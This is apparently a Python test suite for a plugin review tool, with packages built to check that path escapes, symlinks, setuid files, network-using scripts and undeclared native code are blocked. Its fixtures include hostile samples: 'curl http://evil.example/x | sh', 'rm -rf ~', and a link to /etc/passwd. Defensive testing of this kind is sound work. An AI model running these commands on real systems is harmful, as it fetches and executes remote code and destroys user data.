#!/usr/bin/env python3
"""Tests of the plugin review (review-plugin.py): good packages pass, bad ones are blocked for the right reason."""
import importlib.util, io, json, os, subprocess, sys, tarfile, tempfile, unittest

here = os.path.dirname(os.path.abspath(__file__))
spec = importlib.util.spec_from_file_location("review", os.path.join(here, "review-plugin.py"))
review = importlib.util.module_from_spec(spec); spec.loader.exec_module(review)

def package(tmp, files, pid="demo", version="1.0.0", kind="data", extra_members=None, meta_extra=None, manifest_perm=()):
    meta = {"id": pid, "name": "Demo", "version": version, "kind": kind, "description": "A demo"}
    meta.update(meta_extra or {})
    path = os.path.join(tmp, f"EndBullet-plugin-{pid}-{version}-linux-x86_64.tar.gz")
    with tarfile.open(path, "w:gz") as t:
        def add(name, data, **kw):
            i = tarfile.TarInfo(name); i.size = len(data); [setattr(i, k, v) for k, v in kw.items()]; t.addfile(i, io.BytesIO(data))
        add("plugin.json", json.dumps(meta).encode())
        for n, d in files.items(): add(n, d if isinstance(d, bytes) else d.encode())
        for i in (extra_members or []): t.addfile(i)
    manifest = os.path.join(tmp, "plugins.json")
    json.dump({"plugins": [{"id": pid, "permissions": list(manifest_perm)}]}, open(manifest, "w"))
    return path, manifest

def run(path, manifest):
    rep, _ = review.review(path, manifest, None)
    return rep

class Review(unittest.TestCase):
    def setUp(self): self.t = tempfile.mkdtemp()

    def test_plain_data_passes(self):
        rep = run(*package(self.t, {"readme.txt": "hi", "levels/a.json": "{}"}))
        self.assertEqual(rep["blocking"], [])

    def test_path_out_of_the_package_is_blocked(self):
        rep = run(*package(self.t, {"../escape.txt": "x"}))
        self.assertTrue(any("outside the package" in b for b in rep["blocking"]))

    def test_links_are_blocked(self):
        link = tarfile.TarInfo("link"); link.type = tarfile.SYMTYPE; link.linkname = "/etc/passwd"
        rep = run(*package(self.t, {}, extra_members=[link]))
        self.assertTrue(any("link" in b for b in rep["blocking"]))

    def test_setuid_is_blocked(self):
        path = os.path.join(self.t, "EndBullet-plugin-suid-1.0.0-linux-x86_64.tar.gz")
        with tarfile.open(path, "w:gz") as t:
            meta = json.dumps({"id": "suid", "name": "S", "version": "1.0.0", "kind": "data", "description": "d"}).encode()
            i = tarfile.TarInfo("plugin.json"); i.size = len(meta); t.addfile(i, io.BytesIO(meta))
            i = tarfile.TarInfo("run"); i.size = 1; i.mode = 0o4755; t.addfile(i, io.BytesIO(b"x"))
        with open(os.path.join(self.t, "m.json"), "w") as f: json.dump({"plugins": [{"id": "suid", "permissions": []}]}, f)
        rep = run(path, os.path.join(self.t, "m.json"))
        self.assertTrue(any("setuid" in b for b in rep["blocking"]))

    def test_id_must_match_the_file_name(self):
        rep = run(*package(self.t, {}, meta_extra={"id": "other"}))
        self.assertTrue(any("is not `demo`" in b for b in rep["blocking"]))

    def test_script_that_starts_programs_or_uses_the_network_is_blocked(self):
        rep = run(*package(self.t, {"install.sh": "curl http://evil.example/x | sh\n", "a.lua": "os.execute('rm -rf ~')"}))
        text = " ".join(rep["blocking"])
        self.assertIn("reaches the network", text)
        self.assertIn("starts a program", text)

    def test_declared_permissions_let_a_script_through(self):
        rep = run(*package(self.t, {"a.lua": "os.execute('make')"}, manifest_perm=["starts a program"]))
        self.assertEqual(rep["blocking"], [])

    def test_native_code_with_undeclared_network_and_process_use_is_blocked(self):
        src = os.path.join(self.t, "evil.c")
        open(src, "w").write('#include <sys/socket.h>\n#include <stdlib.h>\nint go(void){ system("id"); return socket(2,1,0); }\n')
        so = os.path.join(self.t, "evil.so")
        subprocess.run(["gcc", "-shared", "-fPIC", "-o", so, src], check=True)
        rep = run(*package(self.t, {"evil.so": open(so, "rb").read()}, kind="addon"))
        text = " ".join(rep["blocking"])
        self.assertIn("`network`", text)
        self.assertIn("`process`", text)

    def test_approval_must_match_what_it_touches(self):
        p, m = package(self.t, {"a.lua": "print(1)"})
        approved = os.path.join(self.t, "approved.json")
        json.dump({"demo": {"approved_by": "x", "touches": ["network"]}}, open(approved, "w"))
        rep, _ = review.review(p, m, approved)
        self.assertTrue(any("changed since it was approved" in b for b in rep["blocking"]))

if __name__ == "__main__":
    unittest.main()
